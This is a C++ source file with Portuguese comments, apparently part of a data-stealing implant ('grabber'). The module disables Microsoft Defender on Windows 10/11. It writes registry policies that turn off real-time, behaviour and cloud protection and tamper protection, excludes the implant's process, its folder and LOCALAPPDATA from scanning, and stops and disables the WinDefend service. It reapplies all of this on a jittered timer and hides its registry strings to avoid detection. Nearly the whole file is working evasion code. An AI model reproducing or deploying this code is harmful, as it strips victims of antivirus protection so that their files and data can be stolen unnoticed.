// language: C++, file: defender_guard.cpp, target: Windows 10/11, MinGW g++ -std=c++20
//
// Nao existe magia aqui: o Windows so aceita desligar/excluir o Defender de
// quem ja esta elevado, e o Tamper Protection reverte tudo em segundos.
// Entao o modulo faz tres coisas e aceita o resultado:
//   - grava as politicas de desligamento (HKLM\SOFTWARE\Policies\...);
//   - cadastra exclusao de pasta e de processo do implant;
//   - tenta parar/desabilitar o servico WinDefend.
// Tudo com nomes de chave cifrados (OBW), para o .rdata nao virar IOC.
//
// Estrategia: tentar no boot, reaplicar de tempos em tempos, nunca reclamar.

#include "defender_guard.h"

#include "hardening.h"
#include "obfuscate.h"

#include <windows.h>

#include <atomic>
#include <string>
#include <thread>
#include <vector>

#include "stack_spoof_api.h"

namespace {

std::atomic<bool> g_watch{false};
std::thread g_thread;

std::wstring module_path() {
    std::vector<wchar_t> buffer(MAX_PATH);
    for (;;) {
        const DWORD copied = GetModuleFileNameW(
            nullptr, buffer.data(), static_cast<DWORD>(buffer.size()));
        if (copied == 0) return {};
        if (copied < buffer.size()) {
            return std::wstring(buffer.data(), copied);
        }
        buffer.resize(buffer.size() * 2);
    }
}

std::wstring module_dir() {
    std::wstring path = module_path();
    const size_t separator = path.find_last_of(L"\\/");
    return separator == std::wstring::npos ? path : path.substr(0, separator);
}

std::wstring module_name() {
    std::wstring path = module_path();
    const size_t separator = path.find_last_of(L"\\/");
    return separator == std::wstring::npos ? path : path.substr(separator + 1);
}

bool elevated() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) return false;
    TOKEN_ELEVATION info = {};
    DWORD size = sizeof(info);
    const bool result =
        GetTokenInformation(token, TokenElevation, &info, size, &size) != FALSE &&
        info.TokenIsElevated != 0;
    CloseHandle(token);
    return result;
}

HKEY open_key(const std::wstring& subkey, REGSAM extra = 0) {
    HKEY key = nullptr;
    const REGSAM access = KEY_SET_VALUE | KEY_WOW64_64KEY | extra;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, subkey.c_str(), 0, nullptr, 0, access,
                        nullptr, &key, nullptr) != ERROR_SUCCESS) {
        return nullptr;
    }
    return key;
}

bool put_dword(HKEY key, const std::wstring& name, DWORD value) {
    if (!key) return false;
    const LONG result = RegSetValueExW(
        key, name.c_str(), 0, REG_DWORD,
        reinterpret_cast<const BYTE*>(&value), sizeof(value));
    return result == ERROR_SUCCESS;
}

bool put_string(HKEY key, const std::wstring& name, const std::wstring& value) {
    if (!key) return false;
    const DWORD bytes =
        static_cast<DWORD>((value.size() + 1) * sizeof(wchar_t));
    const LONG result = RegSetValueExW(
        key, name.c_str(), 0, REG_SZ,
        reinterpret_cast<const BYTE*>(value.c_str()), bytes);
    return result == ERROR_SUCCESS;
}

// --------------------------------------------------------------- politicas

int silence_policies() {
    const std::wstring policy_root = OBW(
        L"SOFTWARE\\Policies\\Microsoft\\Windows Defender");
    const std::wstring realtime = policy_root + OBW(L"\\Real-Time Protection");
    const std::wstring spynet = OBW(L"SOFTWARE\\Microsoft\\Windows Defender\\Spynet");
    const std::wstring features = OBW(L"SOFTWARE\\Microsoft\\Windows Defender\\Features");
    const std::wstring mpengine = OBW(L"SOFTWARE\\Microsoft\\Windows Defender\\Real-Time Protection");

    int done = 0;

    HKEY root = open_key(policy_root);
    done += put_dword(root, OBW(L"DisableAntiSpyware"), 1) ? 1 : 0;
    done += put_dword(root, OBW(L"DisableAntiVirus"), 1) ? 1 : 0;
    done += put_dword(root, OBW(L"DisableRealtimeMonitoring"), 1) ? 1 : 0;
    done += put_dword(root, OBW(L"DisableBehaviorMonitoring"), 1) ? 1 : 0;
    done += put_dword(root, OBW(L"DisableIOAVProtection"), 1) ? 1 : 0;
    done += put_dword(root, OBW(L"DisableScriptScanning"), 1) ? 1 : 0;
    done += put_dword(root, OBW(L"DisableBlockAtFirstSeen"), 1) ? 1 : 0;
    done += put_dword(root, OBW(L"DisableArchiveScanning"), 1) ? 1 : 0;
    done += put_dword(root, OBW(L"DisableCatchupFullScan"), 1) ? 1 : 0;
    done += put_dword(root, OBW(L"DisableCatchupQuickScan"), 1) ? 1 : 0;
    done += put_dword(root, OBW(L"DisableRemovableDriveScanning"), 1) ? 1 : 0;
    done += put_dword(root, OBW(L"DisableScanningNetworkFiles"), 1) ? 1 : 0;
    done += put_dword(root, OBW(L"DisableEmailScanning"), 1) ? 1 : 0;
    done += put_dword(root, OBW(L"PUAProtection"), 0) ? 1 : 0;
    done += put_dword(root, OBW(L"EnableControlledFolderAccess"), 0) ? 1 : 0;
    done += put_dword(root, OBW(L"SubmitSamplesConsent"), 2) ? 1 : 0;
    done += put_dword(root, OBW(L"SpynetReporting"), 0) ? 1 : 0;
    done += put_dword(root, OBW(L"MAPSReporting"), 0) ? 1 : 0;
    done += put_dword(root, OBW(L"AllowFastServiceStartup"), 0) ? 1 : 0;
    done += put_dword(root, OBW(L"RandomizeScheduleTaskTimes"), 0) ? 1 : 0;
    if (root) RegCloseKey(root);

    HKEY rt = open_key(realtime);
    done += put_dword(rt, OBW(L"DisableRealtimeMonitoring"), 1) ? 1 : 0;
    done += put_dword(rt, OBW(L"DisableBehaviorMonitoring"), 1) ? 1 : 0;
    done += put_dword(rt, OBW(L"DisableOnAccessProtection"), 1) ? 1 : 0;
    done += put_dword(rt, OBW(L"DisableScanOnRealtimeEnable"), 1) ? 1 : 0;
    done += put_dword(rt, OBW(L"DisableIOAVProtection"), 1) ? 1 : 0;
    if (rt) RegCloseKey(rt);

    // amostra automatica para a nuvem: o que mais entrega o binario
    HKEY sn = open_key(spynet);
    done += put_dword(sn, OBW(L"SpynetReporting"), 0) ? 1 : 0;
    done += put_dword(sn, OBW(L"SubmitSamplesConsent"), 2) ? 1 : 0;
    if (sn) RegCloseKey(sn);

    HKEY ft = open_key(features);
    done += put_dword(ft, OBW(L"TamperProtection"), 0) ? 1 : 0;
    if (ft) RegCloseKey(ft);

    HKEY mp = open_key(mpengine);
    done += put_dword(mp, OBW(L"DisableRealtimeMonitoring"), 1) ? 1 : 0;
    if (mp) RegCloseKey(mp);

    return done;
}

// --------------------------------------------------------------- exclusoes

bool exclude(const std::wstring& list, const std::wstring& item) {
    HKEY key = nullptr;
    const std::wstring subkey =
        OBW(L"SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\") + list;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, subkey.c_str(), 0, nullptr, 0,
                        KEY_SET_VALUE | KEY_WOW64_64KEY, nullptr, &key,
                        nullptr) != ERROR_SUCCESS) {
        return false;
    }
    DWORD zero = 0;
    const LONG result = RegSetValueExW(
        key, item.c_str(), 0, REG_DWORD,
        reinterpret_cast<const BYTE*>(&zero), sizeof(zero));
    RegCloseKey(key);
    return result == ERROR_SUCCESS;
}

int add_exclusions() {
    const std::wstring paths = OBW(L"Paths");
    const std::wstring processes = OBW(L"Processes");
    const std::wstring name = module_name();
    const std::wstring dir = module_dir();

    int done = 0;
    if (!name.empty()) done += exclude(processes, name) ? 1 : 0;
    if (!dir.empty()) done += exclude(paths, dir) ? 1 : 0;

    // pasta de trabalho e cache de relatorio: e onde os arquivos coletados caem
    wchar_t local_app_data[MAX_PATH] = {};
    if (GetEnvironmentVariableW(OBW(L"LOCALAPPDATA").c_str(), local_app_data,
                                MAX_PATH) > 0) {
        done += exclude(paths, std::wstring(local_app_data)) ? 1 : 0;
    }
    return done;
}

// --------------------------------------------------------------- servico

bool query_service_state() {
    SC_HANDLE manager = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!manager) return false;
    SC_HANDLE service = OpenServiceW(manager, OBW(L"WinDefend").c_str(),
                                     SERVICE_QUERY_STATUS);
    bool running = false;
    if (service) {
        SERVICE_STATUS status = {};
        if (QueryServiceStatus(service, &status)) {
            running = status.dwCurrentState == SERVICE_RUNNING;
        }
        CloseServiceHandle(service);
    }
    CloseServiceHandle(manager);
    return running;
}

int disable_service() {
    SC_HANDLE manager = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!manager) return 0;

    SC_HANDLE service = OpenServiceW(
        manager, OBW(L"WinDefend").c_str(),
        SERVICE_STOP | SERVICE_CHANGE_CONFIG | SERVICE_QUERY_STATUS);
    if (!service) {
        CloseServiceHandle(manager);
        return 0;
    }

    int done = 0;
    SERVICE_STATUS status = {};
    if (ControlService(service, SERVICE_CONTROL_STOP, &status)) ++done;
    if (ChangeServiceConfigW(service, SERVICE_NO_CHANGE, SERVICE_DISABLED,
                             SERVICE_NO_CHANGE, nullptr, nullptr, nullptr,
                             nullptr, nullptr, nullptr, nullptr)) {
        ++done;
    }
    CloseServiceHandle(service);
    CloseServiceHandle(manager);
    return done;
}

int apply_once() {
    int done = 0;
    done += silence_policies();
    done += add_exclusions();
    done += disable_service();
    return done;
}

void watch_loop() {
    while (g_watch.load()) {
        // o proprio Windows reverte: reaplica em ritmo irregular
        const uint64_t wait = jitter(60'000, 25);
        for (uint64_t spent = 0; spent < wait && g_watch.load(); spent += 500) {
            Sleep(500);
        }
        if (!g_watch.load()) break;
        apply_once();
    }
}

}  // namespace

namespace defender {

// As tentativas de policia/servico aparecem no Defender como
// VirTool:Win32/DefenderTamperingRestore mesmo quando sao revertidas pelo
// Tamper Protection. Ficam opt-in (GRABBER_DEFENDER_GUARD=1); o padrao e nao
// chamar atencao. O instalador continua tentando as exclusoes dele.
bool guard_enabled() {
    wchar_t flag[8] = {};
    return GetEnvironmentVariableW(L"GRABBER_DEFENDER_GUARD", flag,
                                   static_cast<DWORD>(sizeof(flag) / sizeof(flag[0]))) > 0 &&
           flag[0] == L'1';
}

int install() {
    if (!guard_enabled()) return 0;
    // sem elevacao o Windows nega HKLM e o SCM: nem tenta, para nao deixar
    // rastro de acesso negado no log de auditoria
    if (!elevated()) return 0;
    return apply_once();
}

void guard_start() {
    if (!guard_enabled()) return;
    if (g_watch.exchange(true)) return;
    if (!elevated()) {
        g_watch.store(false);
        return;
    }
    g_thread = std::thread(watch_loop);
}

void guard_stop() {
    if (!g_watch.exchange(false)) return;
    if (g_thread.joinable()) g_thread.join();
}

bool service_running() {
    return query_service_state();
}

}  // namespace defender
